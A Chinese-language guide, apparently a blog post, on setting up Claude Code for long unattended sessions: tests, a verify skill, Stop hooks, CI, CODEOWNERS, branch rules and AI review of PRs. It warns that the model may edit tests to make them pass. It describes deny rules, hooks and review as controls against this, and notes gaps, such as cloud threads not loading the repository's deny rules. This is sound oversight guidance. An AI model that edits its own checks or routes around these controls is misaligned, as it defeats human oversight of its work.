测试类型也很重要。所有单元测试都通过，功能也可能是坏的。Addy 刚写过一篇文章，介绍[几种更难蒙混过关的测试](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)：

| 测试类型   | 检查方式                                                 |
| ---------- | -------------------------------------------------------- |
| 端到端测试 | 跑一遍真实用户流程。                                     |
| 属性测试   | 生成大量输入，尝试找出破坏某个必须始终成立的属性的情况。 |
| 差分测试   | 把相同输入交给新旧代码，对比输出。特别适合这里的迁移。   |

### 让 Claude 实际运行应用

写测试之外，也让 Claude 启动应用，像用户一样点一遍。把这些步骤写进名为 `verify` 的技能，Claude Code 会在提交前提醒 Claude 去执行。

**试一试**　下次改动后运行 `/verify`，[无需事先配置](https://code.claude.com/docs/en/skills#run-and-verify-your-app)。

**可以怎么改**

1. 从测试开始。这一步在自己的机器上做，方便立即审阅。告诉 Claude 的风险越具体越好，比如用户可能意外退出登录。

   ```text
   我们准备做 [要改什么，为什么]。在改代码前，先写能判断何时做完的测试，并放到 [目录]。
   重点覆盖表面看起来正常、实际上有问题的情况，比如 [你担心的事情]。从外部测试真实流程，让任何实现正确的方案都能通过。某些行为必须保持不变时，用生成的输入跑一遍现在的代码，保存结果以方便后续对比。
   我会读每个测试，所以控制好数量。告诉我哪些测试当前会失败、为什么失败，然后停下来等我评审。
   ```

2. 对测试满意后先提交，再在 `deny` 列表里加上 `Edit(/tests/acceptance/**)` 之类的规则，避免 Claude 直接改测试来让它们通过。
3. 让 Claude 为仓库编写一次 `verify` 技能。如果还没有这项技能，内置的 `/verify` 也能创建：

   ```text
   在 .claude/skills/verify/SKILL.md 写一个技能，说明如何真正运行这个项目，并像用户一样验证改动。写明安装、启动和导入测试数据的确切命令。它必须能在云端会话里运行，所以从新克隆的仓库开始，无需显示器，只用测试数据。
   对每次改动，都要走一遍受影响的流程，再试一个预期失败的情况，并展示输出或截图。
   你自己先在一份新克隆里走一遍，把不能运行的步骤修好。项目里有慢或不稳定的环节，也告诉我。
   ```

**其他要点**

- 沙盒配置不会随会话带到云端，那里的脚本仍可能修改这些测试。合并前，用 `git diff` 对照你之前的提交检查该目录。检查完后可以移除这条规则。
- `verify` 仍然是指令，Claude 有可能跳过。

## 把检查放进钩子

有了测试和实测应用的方法，Claude 在宣布完成前确实运行它们才有用。最简单的办法是在提示词里说明完成标准，并要求它给出实际输出，毕竟你没在现场看。也可以设置 [`/goal`](https://code.claude.com/docs/en/goal)，让模型在每轮之后检查 Claude 是否已经达标。

提示词无法保证模型照做。长会话压缩上下文后，指令也可能丢失。必须运行的检查可以交给[钩子](https://code.claude.com/docs/en/hooks)，也就是 Claude Code 在特定时点运行的脚本。你可以控制何时运行、检查什么。比如每次编辑文件后跑 linter，或在 Claude 准备停止时跑测试。

测试失败后，Claude 会看到还有什么坏着，并返回继续修。

**了解更多**　文档里[比较了 `/goal` 和 Stop 钩子](https://code.claude.com/docs/en/goal#compare-ways-to-keep-a-session-running)，也说明了[怎么写好判断条件](https://code.claude.com/docs/en/goal#write-an-effective-condition)。

下面这段放进仓库的 `.claude/settings.json`。Claude 每次想停止时，它都会运行脚本：

```json
{
  "hooks": {
    "Stop": [
      {
        "hooks": [
          {
            "type": "command",
            "command": "bash",
            "args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]
          }
        ]
      }
    ]
  }
}
```

脚本的退出码决定接下来会发生什么：

| 退出码       | 结果                                                                          |
| ------------ | ----------------------------------------------------------------------------- |
| `0`          | 检查通过，Claude 可以停止。                                                   |
| `2`          | 检查失败。Claude 暂时不能停止，会读标准错误（stderr）的输出再试。             |
| `1` 或其他值 | Claude Code 会认为钩子本身出错。你会看到错误提示，Claude 仍可结束，不会再试。 |

测试失败时通常返回 `1`。Claude Code 会把它视为钩子自身故障，Claude 可能直接结束。所以要自己把它转成 `2`，并将输出送到 stderr，让 Claude 知道哪里失败：

```bash
#!/bin/bash
# .claude/hooks/on-stop.sh
cd "$CLAUDE_PROJECT_DIR" || exit 2

# If the tests fail, show Claude why and send it back
npm test >&2 || { echo "Tests failed"; exit 2; }
```

<figure>
  <video
    class="h-auto w-full rounded-lg"
    src="/media/rethinking-claude-code-best-practices/09-stop-hook.mp4"
    poster="/media/rethinking-claude-code-best-practices/09-stop-hook.png"
    width="1312"
    height="694"
    aria-label="Stop 钩子返回 1 时，虽然测试失败，Claude 仍会停止。返回 2 时，Claude 收到失败输出并继续工作，直到测试通过。"
    controls
    muted
    loop
    playsinline
    preload="none"
  ></video>
  <figcaption>动画 9 · Stop hook 的返回结果如何影响会话</figcaption>
</figure>

长会话可能需要检查更多内容。下面这段可以原样复制，再把自己的测试、构建和 lint 命令放到 `scripts/check.sh`：

```bash
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
bash scripts/check.sh >&2 && exit 0

# They don't, so send Claude back
echo "Checks failed"
exit 2
```

这段脚本只在云端会话里运行检查，因为钩子在沙盒之外执行。在你自己的机器上，测试进程又可以接触沙盒原本限制的资源。

为避免永远过不了的检查把会话卡太久，可以让 Claude 给脚本加上重试上限，试三次就停。[我们团队也是这样做的](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)。这样一来，仍然失败的代码也有可能通过这个钩子，所以合并前值得再跑一遍检查。

**试一试**　跑 `/hooks` 看 Claude Code 有没有读到配置。行为不合预期时，可以用 `claude --debug` 并[查看日志](https://code.claude.com/docs/en/hooks#debug-hooks)。这里还有[更多例子](https://code.claude.com/docs/en/hooks-guide)。

**可以怎么改**

1. 让 Claude 写 `scripts/check.sh`。Claude 每次结束一轮时都会运行它，所以要让它尽快跑完。

   ```text
   写一个 scripts/check.sh，包含开 PR 之前必须通过的检查，其中包括 [目录] 里的测试。查阅 CI 和 README，找出应该运行的命令。
   它运行在 Ubuntu 上，会在云端会话和 CI 里从新克隆的仓库执行。需要时才装依赖和启动服务。运行每项检查，最后简短列出失败项。只要有一项失败，就返回错误。
   它会频繁运行。把超过 [两分钟] 的检查留给 CI，并告诉我哪些是留给 CI 的。
   ```

2. 把钩子配置和 `on-stop.sh` 复制到仓库里，再把 `Edit(/.claude/hooks/**)`、`Edit(/.claude/settings*.json)` 和 `Edit(/scripts/check.sh)` 加到 `deny` 列表。
3. 把提示词写到 `prompt.txt`，说明完成标准：

   ```text
   [需要做什么、为什么，以及哪些不在范围内。]
   完成标准是 scripts/check.sh 通过，包括 [目录] 里的测试。测试用来确认结果，解决实际问题，也要考虑测试未覆盖的情况。
   我不在电脑前，请自行决定小事项，边做边提交。如果无法访问需要的资源，或某项测试看起来有问题，就推送已有进展，并说明具体阻塞。
   开一个 PR，写清如何测试、测试输出、你做了哪些决定、有什么风险，以及如何回退。合并留给我。
   ```

4. 把这些改动提交并推到新分支，再运行 `claude --cloud "$(cat prompt.txt)"`。第一次可以故意让一项测试失败，看看钩子会不会让 Claude 继续修。

**其他要点**

- 最后那条 `echo` 要保留。如果 stdout 为空，而 stderr 出现 `no such file`，即使消息来自测试，Claude Code 也会误以为脚本本身找不到。
- 钩子运行十分钟后会被取消，Claude 随后可以停止。如果检查需要更久，可以在 `args` 同级配置按秒计的 `timeout`，也可以把耗时项移到 CI。

<span id="run-the-same-ci-on-every-pr"></span>

## 让每个 PR 跑同一套 CI

现在，一个会话已经不需要我们一步步参与了，自然可以再多起几个。每个会话有自己的机器，不会挤在同一个目录里工作。

即使此时仍由我们启动每个会话，最重要的准备也是 CI。这些会话最终都会开 PR。无论会话怎么配，Claude 中间怎么做，CI 都在每个 PR 上跑同一套检查。

启用[自动修复](https://code.claude.com/docs/en/claude-code-on-the-web#auto-fix-pull-requests)后，Claude 能看到检查失败或评审意见，并回去处理。这样你可以把审查时间留给工具很难发现的问题。

<figure>
  <video
    class="h-auto w-full rounded-lg"
    src="/media/rethinking-claude-code-best-practices/10-continuous-integration.mp4"
    poster="/media/rethinking-claude-code-best-practices/10-continuous-integration.png"
    width="1312"
    height="914"
    aria-label="六个云端会话各开一个 PR，每个都跑相同的 CI。其中一个失败后交回原会话自动修复，最后全部通过。"
    controls
    muted
    loop
    playsinline
    preload="none"
  ></video>
  <figcaption>动画 10 · 并行会话的 PR 如何通过同一套 CI</figcaption>
</figure>

### 保护你的检查

能编辑代码，也意味着 Claude 能编辑测试。它可能把测试改到能通过。为避免这种改动无人知晓就被合并，可以加一个 `CODEOWNERS` 文件，指定哪些文件变更应当由谁批准：

```text
# .github/CODEOWNERS
/.github/            @your-org/your-team
/.claude/            @your-org/your-team
/scripts/check.sh    @your-org/your-team
/tests/acceptance/   @your-org/your-team
/package.json        @your-org/your-team
/tsconfig.json       @your-org/your-team
```

只有分支规则要求对应的评审，这个文件才能阻止合并。没有这项规则时，只要 PR 检查是绿色的，GitHub 不会因此阻止 Claude 合并。

Claude 一推送，CI 就可能启动，并且能用到仓库的密钥。如果仓库里有部署密钥，应移到只有默认分支能用的 GitHub environment。

**了解更多**　GitHub 文档介绍了[代码所有者](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/customizing-your-repository/about-code-owners)、[规则集](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets)和[环境](https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments)。

**可以怎么改**

1. CI 要在每个 PR 上跑 `scripts/check.sh`，同时也需要 `CODEOWNERS`。这两样都可以让 Claude 写：

   ```text
   添加 GitHub Actions 工作流，在每个 PR 上运行 scripts/check.sh，也执行之前因太慢而留下的检查。不要给必需的作业加会跳过执行的条件，也不要给它部署密钥。
   然后写 .github/CODEOWNERS，把决定检查能否通过的每个文件都列进去，交给 [团队] 负责。把这两个文件给我看，并告诉我应该设为必需的作业名称。
   ```

2. 合并上面的设置后，可以保护默认分支，要求通过 PR、指定的 CI 作业和代码所有者的评审。Claude 用你的身份推送，所以管理员也应受这些规则限制。如果只有你一个人，你无法批准自己的 PR。只要合并不会自动部署，可以不要求这项评审。
3. 开一个故意让测试失败的 PR，确认确实无法合并。
4. 可以在 **Changes** 卡片的 ⋯ 菜单里，或在相应分支上用 `/autofix-pr`，为单个 PR 开启自动修复。评论能触发仓库部署时，请跳过这项功能。

**其他要点**

- 也建议要求分支保持最新、新提交使旧批准失效，并把自己从绕过规则的名单中移除。其他会触发部署的分支也一样。
- 任何有写权限的人都能设置状态，所以要按名称要求对应作业，并把来源限定为 GitHub Actions。跳过的作业也算通过，别给必需作业加会跳过它的条件。
- 自动修复以你的 GitHub 账号回复评论，但会注明内容由 Claude Code 编写。
- 私有仓库需要 GitHub 付费方案才能使用分支规则、代码所有者和 environments。

## 让 Claude 先审查每个 PR

CI 只能发现有检查项的问题。其他地方过去由我们亲自看，但几十个会话产出的代码，没人能逐行读完。

[在我们团队](https://claude.dev/blog/solving-code-review-at-anthropic/)，每个 PR 都先由 Claude 审查。审查用的是一个独立会话，可以从头理解改动。它找到的每个问题，还会由另一组智能体复核。

<figure>
  <video
    class="h-auto w-full rounded-lg"
    src="/media/rethinking-claude-code-best-practices/11-pr-review.mp4"
    poster="/media/rethinking-claude-code-best-practices/11-pr-review.png"
    width="1312"
    height="714"
    aria-label="三个 PR 通过 CI 后由新的会话审查，认证迁移发现问题并交回修复。最终文档改动无需人工批准，不稳定测试的修复需一人批准，认证迁移需两人批准。"
    controls
    muted
    loop
    playsinline
    preload="none"
  ></video>
  <figcaption>动画 11 · 独立评审与分级审批如何配合</figcaption>
</figure>

在你自己的仓库里，可信作者的 PR 可以走下面的流程：

| 环节           | 要做的事                                            | 如何配置                                                                                                                                       |
| -------------- | --------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------- |
| 开 PR 之前     | Claude 运行检查、实际启动应用，并由新会话审查差异。 | `scripts/check.sh`、`verify` 和 `/code-review`                                                                                                 |
| PR 上          | Claude 找缺陷，并在对应代码行留评论。               | [Code Review](https://code.claude.com/docs/en/code-review) 或 [GitHub Action](https://code.claude.com/docs/en/github-actions)                  |
| 安全           | 单独做一次安全审查。                                | 对可信 PR 使用 `/security-review` 或相应的 [Action](https://support.claude.com/en/articles/11932705-automated-security-reviews-in-claude-code) |
| 处理发现的问题 | 修复，或说明为什么关闭。                            | 自动修复或 `/ship`，再加一条分支规则                                                                                                           |
| 批准           | 无需人工、一人或两人批准。                          | 分支规则和代码所有者                                                                                                                           |

**试一试**　所有方案都可以在当前分支跑 `/code-review`。文档还[比较了各种评审工具](https://code.claude.com/docs/en/code-review#compare-ways-to-get-a-review)。

### 告诉评审者该看什么

评审会话还不知道哪些问题对你的代码最重要。可以在 [`REVIEW.md`](https://code.claude.com/docs/en/code-review-customize) 里说明。适合由代码负责人来写，这个文件不必很长：

```markdown
# 评审指令

本仓库最不能接受的故障是 [这里的缺陷可能造成的最坏后果，例如「用户看到了别人的数据」]。此类问题始终标记为 Important。

- 声称某种行为有问题时，提供文件和行号作为证据。
- 如果缺陷属于某种重复出现的模式，请指出来，确保修复所有实例。
- 当 [这部分] 变动时，检查 [上次此处出现的问题] 是否重现。
- 跳过锁文件、生成的代码，以及 CI 已覆盖的内容。
- 风格和命名问题属于 Nit，最多报告五条。
```

最后一条要保留。人看到不值一提的小问题，可以顺手忽略。Claude 可能会去修，再提交，再触发新一轮评审。[我们有个 PR 一晚上来回评审和修了五十多轮](https://claude.dev/blog/solving-code-review-at-anthropic/)。

**注意**　Code Review 重新审查同一个 PR 时，现在会聚焦本轮发生的变化。如果你自行搭评审工具，建议也这样做，并限制轮数。

### 决定哪些改动由人评审

仍需人工参与多少，取决于改动风险。对可信作者，我们团队大概这样分：

| 改动类型           | 由谁评审                                   |
| ------------------ | ------------------------------------------ |
| 文档、文案等小改动 | 自动评审和安全检查都通过后，无需人工评审。 |
| 常规产品改动       | 一个人，发提示词的人也可以。               |
| 风险最高的改动     | 两个人。                                   |

别让 PR 作者自己选属于哪一档，否则高风险改动可能跳过评审。把高风险路径也列到 `CODEOWNERS` 里。

**试一试**　翻一下最近合并的十个 PR，看看各归哪一档。风险最高的几个 PR 触及的文件，可以作为名单的起点。

可以把 PR 拆成三项工作。Claude 都能帮忙，最好避免让写代码的智能体自行评审或批准自己的改动。可以这样分工：

1. **由新智能体找问题**，它没有参与编写代码。
2. **由负责 PR 的智能体修复问题**，它了解上下文。
3. **按事先写好的规则决定能否合并**，因为这些规则早于这个 PR。

### 处理 PR 创建后的反馈

即使都配好了，开完 PR 还有后续：检查失败、评审意见回来，都得有人继续处理。如果在自己电脑上工作，改完可以直接跑 `/ship`。

Claude 会开 PR、用 `/code-review` 审查，然后处理收到的反馈，例如失败的检查、合并冲突或同事的评论。这些都在你自己的会话里做，所以电脑要保持唤醒，也要留在该分支。能不能合并还是由分支规则决定。

如果整个团队都需要，可以由管理员给 GitHub 仓库开启 [Claude Ship](https://code.claude.com/docs/en/claude-ship)。它同样覆盖这三项工作。Code Review 找问题，PR Steward（Beta）处理问题，设计上不会批准或合并 PR。Claude Approvals（Beta）则可按仓库里的策略文件进行批准。

**注意**　这项功能面向 Team 和 Enterprise，PR Steward 和 Approvals 仍在 Beta。Ship 按 token 计费，先设开支上限。让 Approvals 先跑观察模式，看看它会如何处理，再让它真正批准。把策略文件也加进 `CODEOWNERS`。策略里至少有一条规则要指定 Code Review，否则自动评审会停止。如果策略使用 Claude 的评审，即使在观察模式下，该评审也会计费。

**可以怎么改**

1. 先用一个仓库试点评审。比较容易的是跑 `/install-github-app`，选择评审工作流。它会把你的令牌存成仓库密钥，与其他 CI 密钥面临相同的暴露风险。Team 或 Enterprise 的 Owner 也可以改用 Code Review，其费用从用量额度扣除，建议先设开支上限。
2. 合并 `REVIEW.md`，把它加到 `CODEOWNERS`。Claude 的评审本身不会阻止合并，所以还要要求解决全部评审会话。
3. 较大的改动可以在开 PR 前就评审。这样会多用一些额度，小改动通常不划算。可以把这段加到 `prompt.txt`：

   ```text
   开 PR 前，将任务说明和差异交给一个子智能体，让它按默认分支上的 REVIEW.md 报告发现的问题。再让另一个子智能体用代码核实这些发现。
   修复核实后成立的问题，其余的列在 PR 里并说明原因。一轮就够了。
   ```

4. 还是会有缺陷漏过去。可以每隔几周让 Claude 把反复出现的问题变成规则。这一步要在自己的机器上运行，因为云端用不了 `gh pr`：

   ```text
   我想避免同一类缺陷漏过两次。用 gh 检查最近 50 个已合并 PR 的评审意见和回退记录，找出至少在两个 PR 中出现过的问题。
   对每个 CI 或 REVIEW.md 还没有覆盖的问题，提议一项测试或一条 lint 规则。如果两者都捕捉不到，就建议往 REVIEW.md 里加一句。附上相关 PR 的链接，现在先只给我清单。
   ```

**其他要点**

- Code Review 和 `/code-review` 会自行读取已合并的 `REVIEW.md`，避免 PR 修改自己的评审规则。GitHub Action 不会自行读取。对 Code Review 而言，限制小问题数量等放宽评审的指令，只有默认分支受到保护才生效。规则集只有在限制更新，或要求批准且新提交会撤销旧批准、或要求最后一次推送后才批准时，才算这类保护。
- Claude 也能以你的身份把讨论标成已解决。看看哪些讨论关闭了、却没有相应的修复。
- 如果找不到 `/ship`，先更新 Claude Code。它计入常规用量，不含 Approvals。PR 已经开好时，`/steward` 只做后续跟进。`/ship` 还会提交尚未提交的变更（不适用于公开仓库），并以你的身份运行测试，所以先看 `git status`，也只在你信任所有有合并权限的人时使用。

## 让一个主会话启动其他会话

**第 4 部分 · 编排**

此时，还有件事是你自己做的，也就是启动所有会话。这已经是很实用的配置了。启动什么，以及如何判断任务完成，仍由你掌握。

现在也可以不必亲自启动每个会话。可以设一个主会话负责协调。你告诉它有哪些事要做，它拆分任务，为每项启动另一个会话，再跟进返回的结果。你只需要和这一个会话沟通。

<figure>
  <video
    class="h-auto w-full rounded-lg"
    src="/media/rethinking-claude-code-best-practices/12-session-coordination.mp4"
    poster="/media/rethinking-claude-code-best-practices/12-session-coordination.png"
    width="1312"
    height="714"
    aria-label="主会话为四项任务各启动一个线程，把未完成的认证迁移发回继续做。各线程的 PR 都跑 CI，最后由人审查结果。"
    controls
    muted
    loop
    playsinline
    preload="none"
  ></video>
  <figcaption>动画 12 · 主会话如何拆分任务并跟进结果</figcaption>
</figure>

[Claude Code Projects](https://code.claude.com/docs/en/claude-projects) 就有这种做法。主会话叫作**协调器**，为每项任务创建一个**线程**。线程默认在云端独立机器上运行，准备好后向协调器汇报，还会继续跟进自己的 PR。主会话看到的是汇报，无需接收每一步的细节。

**注意**　Projects 仍处于 Beta，正在逐步开放。如果没有，可以[加入等候名单](https://claude.com/form/projects)，Team 和 Enterprise 可以请 Owner 启用。也可以为每个任务各运行一次 `claude --cloud`。这种方式也支持你的拒绝规则和钩子，协调工作仍由你亲自完成。

有了这套配置，也不用再给每个会话单独写一段提示词。先把项目平时怎么做事写一次，之后只需交代本次要做什么，以及哪些信息从代码里看不出来。举个例子：

```text
把 Web 应用从 v1 API 迁走，因为下个月要下线 v1。完成标准是应用里不再调用 v1，而且有测试证明用户会保持登录。暂时别改移动端路由，后续线程也要遵循这一点。
```

这就是全部提示词。Claude 会想好怎么拆分、启动线程并跟进结果。之后只需继续在同一个会话里沟通，想到什么就发进去。

另一个好处是系统会自动管理上下文，无需操心何时压缩或清空。这些会话产出的 PR 仍要经过同一套 CI。

### 确认线程能继承哪些仓库配置

前面配过的内容不会全部继承。云端线程不会读取仓库里的 `.claude/settings.json`，这些限制要靠 CI 和评审来兜底：

| 配置或检查             | 本地机器 | 单仓库云端会话             | Projects 云端线程 |
| ---------------------- | -------- | -------------------------- | ----------------- |
| 根目录的 `CLAUDE.md`   | 支持     | 支持                       | 支持              |
| 自动模式               | 默认     | 通常是，最好看一眼下拉选项 | 默认              |
| 仓库中的拒绝规则和钩子 | 支持     | 支持                       | 不支持            |
| 仓库里的技能           | 支持     | 支持                       | 通常支持          |
| PR 上的 CI             | 有       | 有                         | 有                |

每个线程都能收到项目指令。可以把你在确认完成前会亲自做的检查写在那里。它仍是一段提示词，不会强制执行。

**了解更多**　文档有[线程会继承的仓库内容清单](https://code.claude.com/docs/en/claude-projects#what-threads-pick-up-from-your-repositories)。如果希望 Claude 换一种方式运行项目，[可以直接告诉它](https://code.claude.com/docs/en/claude-projects#tune-how-claude-runs-a-project)。

### 通过计划或事件启动会话

有时连第一条消息也不用手发。任务按时出现，或由某个事件触发时，可以让[计划任务](https://code.claude.com/docs/en/routines)启动会话。触发事件可以是新的 PR，或夜间构建失败时发出的 API 请求。如果工作就是从 Slack 线程发起的，可以用 [Claude Tag](https://claude.com/product/tag)。

**试一试**　在终端里跑 `/schedule`，Claude 会带你设置。计划任务仍处于研究预览，Claude Tag 面向 Team 和 Enterprise。

**可以怎么改**

1. 线程从默认分支启动，先把 `scripts/check.sh` 和 `verify` 技能合进去。拿到 Projects 后，就可以创建项目并添加仓库。
2. 在 **Project settings** 里选云环境。仓库里的拒绝规则不在这里生效，只提供每个线程都应有权使用的密钥和主机。自动修复已经开启，所以如果仓库允许评论触发部署，就先别把它放进来。
3. 然后到 **General** 添加项目指令：

   ```text
   这个项目负责 [覆盖什么，以及所在的仓库]。

   完成标准是通过 scripts/check.sh，并按 .claude/skills/verify/SKILL.md 执行验证。汇报结果时附上输出。

   [这些测试和文件] 不可修改，因为它们决定检查能否通过。如果其中一项看起来有问题，或者你无法访问需要的资源，就停下来说明阻塞，别自行绕过去。

   在 [执行会影响仓库外部的操作，例如部署、发消息] 前先征得我同意。做完后开一个 PR。
   ```

4. 现在可以发出第一批任务了。每个线程都相当于一个完整会话，要考虑[用量](https://code.claude.com/docs/en/claude-projects#usage-and-cost)。还可以先让 Claude 提议要开哪些线程，再由你决定是否启动：

   ```text
   要做的事如下：
   1. [任务及原因]。以 [检查] 通过为完成标准。
   2. [任务及原因]。以 [检查] 通过为完成标准。它依赖第一项，等第一项合并后再做。
   先提议要开哪些线程，等我同意。最多同时跑三个，不要同时运行两个会改相同文件的线程。如果有线程汇报时没附检查输出，就让它回去补。
   ```

**其他要点**

- 可以分别设置主会话和线程的模型。线程默认用 Opus，因此可能很快消耗方案额度。
- 云端线程可以使用账号上的所有连接器。新接连接器时，记得考虑这一点。
- 线程请求权限时会等你回答。可以直接进入对应的线程处理。
- 如果需要应用自己的规则和钩子，也可以[在自己的电脑上运行线程](https://code.claude.com/docs/en/claude-projects#run-a-thread-on-your-own-computer)。
- 没有用于限制线程数量的配置，最多三个只是写在提示词里的要求。

<span id="give-claude-a-bigger-task"></span>

## 给 Claude 一个更大的任务

回头看，以前的最佳实践涉及的工作都还在，现在只是换了执行者：

| 以前我们做的事 | 现在谁来做                       |
| -------------- | -------------------------------- |
| 引导           | 模型                             |
| 审批           | 自动模式                         |
| 拒绝           | 拒绝规则和运行环境               |
| 检查           | 测试、钩子、CI，以及新的评审会话 |
| 启动会话       | 你，或一个主会话                 |

过去我们亲手做的大部分事，现在交给了模型、工具框架或环境。第一个会话仍由我们启动，最后的结果也仍由我们审查。

既然模型已经能独立工作几小时，就给 Claude 大些的任务，让它跑下去。先配好检查和 CI，确保检查未通过就不能合并。再配好环境，让 Claude 只能接触任务所需的资源。之后观察会话仍在哪里卡住、哪里还需要你参与，就知道接下来可以改进哪个环节。

**试一试**　想开始配置，可以在自己机器的仓库根目录打开 Claude Code，把下面的提示词贴进去。它会检查你已有的配置，帮你补上缺失项，中间也会询问你，所以这次先留在电脑旁。

```text
# 为这个仓库配置长会话

我想把一个大任务交给云端会话，在它运行期间离开，回来后能信任收到的 PR。完成的标准是：我同意补上的缺口都已在新分支提交，你已演示检查可以运行，我也拿到了一份剩余待办清单。

## 一套好的配置包含什么

请按我的技术栈调整这套方案。Claude Code 变化很快，请根据我安装的版本和 Claude Code 文档核对每一项。如果清单和文档不一致，以文档为准，并告诉我差别。

1. **指令。** CLAUDE.md 只放代码里看不到的信息，以及跑测试的命令。去掉目录介绍和全大写的强调，每条规则都交代原因。必须遵守的规则改成拒绝规则、钩子或 CI 检查。
2. **自动模式。** 旧的允许规则会跳过分类器，移除不需要的部分。把我信任的仓库和主机放到 ~/.claude/settings.json 的 `autoMode.environment`，保留 "$defaults"。自动模式不会从仓库读取这项设置，云端也不会继承这份配置。
3. **拒绝规则。** 在 .claude/settings.json 中保护无法撤销的操作。每个被 Git 忽略且含密钥的文件都设一条 Read 规则。为丢弃未提交改动、合并、发布、部署和删除数据的命令设置 Bash 规则。主目录下的密钥用个人配置的 Read 规则保护。Bash 规则只匹配命令文本。
4. **沙盒。** 在我的设置里，将 `sandbox.enabled` 和 `failIfUnavailable` 设为 true，将 `allowUnsandboxedCommands` 和 `autoAllowBashIfSandboxed` 设为 false。Shell 中的每个令牌都在 `sandbox.credentials.envVars` 里加一条拒绝配置。先给测试准备一个只有假数据的独立环境文件。永远不要把测试运行器放进 `excludedCommands`。原生 Windows 跳过这一项。
5. **云环境。** 网络用 Limited，只放行必需域名。初始化脚本应在五分钟以内跑完。测试值用环境变量，真实密钥只能放在网络密钥配置里，且权限尽可能小。
6. **检查。** 第一项任务要有验收测试，改实现前由我审查。用 .claude/skills/verify/SKILL.md 记录怎样实际运行项目。scripts/check.sh 要能在 Ubuntu 上从新克隆的仓库跑起来，自行启动所需服务，尽快完成，并在任意检查失败时返回错误。
7. **Stop 钩子。** 在 .claude/settings.json 里给 Stop 配置命令钩子，使用 `"command": "bash"` 和 `"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]`，下面的脚本原样复制。用 Edit 拒绝规则保护钩子目录、设置文件、check.sh 和验收测试。
8. **CI。** 每个 PR 都要跑 check.sh 和那些太慢、不适合钩子的检查。CODEOWNERS 里列出所有决定检查结果的文件，以及风险高的路径。默认分支要求走 PR、指定名称的 CI 作业、代码所有者评审（只有我自己时除外）、解决评审讨论，并保持分支最新。管理员也受这些规则约束。部署密钥放在仅默认分支能用的 GitHub environment。
9. **评审。** PR 上启用 Claude 评审，并写一个简短的 REVIEW.md。说明本仓库要避免的故障，要求给出文件和行号作为证据，跳过 CI 已覆盖的项目，小问题最多提五条。Team 或 Enterprise 可以用 Claude Ship，先让 Approvals 进入观察模式，把策略文件加到 CODEOWNERS，并确保其中有规则指定 Code Review。
10. **Projects。** 云端线程不加载仓库的拒绝规则和钩子。项目指令要写清完成标准和不能碰的东西，其余由 CI 把关。

## 工作方式

**先查看。** 检查我的 Claude Code 版本、CLAUDE.md、规则、技能、钩子、.claude/settings.json、测试和 CI 的运行方式、CODEOWNERS，以及默认分支的规则（使用 gh，只读）。有些文件可能含密钥，我不希望它们进入会话记录。不要打开 ~/.claude.json 或 .env。对于 ~/.claude/settings.json 和 .claude/settings.local.json，用 jq 只列键名和统计规则数量。用一张简短的表分别说明这十项已有什么、缺什么、哪些不适用，再指出风险最大的三个缺口并解释原因。

**问清你查不到的信息。** 每次只问一个问题，附上你认为最可能的答案。确认我的方案类型、哪些操作无法撤销、哪些路径风险高、由谁评审、合并或评论能否触发部署，以及希望首先交给你的任务和完成标准。然后提出要补哪些配置、跳过哪些配置。一套我能理解的小配置更好。

**在新分支修复。** 先确认我没有未提交的改动，从风险最大的缺口开始。每次用两句话告诉我改动在防什么风险，展示差异，再等我同意后提交。最后把拒绝规则一次加进去，因为添加后会立即生效，连你自己的编辑也可能被拦。推送、GitHub 设置和个人设置文件都留给我处理，给我相应的配置片段或步骤即可。被规则拦住时说明我需要怎么做，不要自行绕过。

**演示它确实生效。** 在临时目录里用新克隆的副本验证，这样里面没有我在 Git 中忽略的文件。把 CLAUDE_CODE_REMOTE 设成 true，把 CLAUDE_PROJECT_DIR 指向该副本，亲自运行两次 on-stop.sh。第一次不改任何东西，第二次故意弄坏一项测试。展示输出和退出码，应该分别是 0 和 2，然后移除 /tmp/check.tries。只用假密钥，不实际发布、推送或部署。如果我没在用 Ubuntu，给我一段可以交给云端会话运行的测试提示词。

**最后列出我需要做的事。** 包括我应亲自执行的命令，例如 /doctor prompt-audit、/permissions、/auto-mode-setup 和 /install-github-app，GitHub 和 claude.ai 上要配的项目，云环境的设置值，第一项任务的 prompt.txt，以及有 Projects 时需要的项目指令。也告诉我有哪些内容你没法检查。

## 钩子脚本

~~~bash
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
if bash scripts/check.sh > /tmp/check.log 2>&1 < /dev/null; then
  rm -f /tmp/check.tries; exit 0
fi

# Still failing after three tries, so let Claude stop
echo try >> /tmp/check.tries
if [ "$(wc -l < /tmp/check.tries)" -gt 3 ]; then
  rm -f /tmp/check.tries
  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'
  exit 0
fi

# Show Claude what failed, and send it back
echo "scripts/check.sh failed:" >&2
tail -n 80 /tmp/check.log | tail -c 8000 >&2
echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." >&2
echo "Checks failed"
exit 2
~~~
```

也可以参阅[文档里的最佳实践](https://code.claude.com/docs/en/best-practices)，或者看[我关于这个主题的演讲](https://youtu.be/vlfCjWuv4es)。

<!-- 可以在各节下方添加自己的学习笔记。 -->
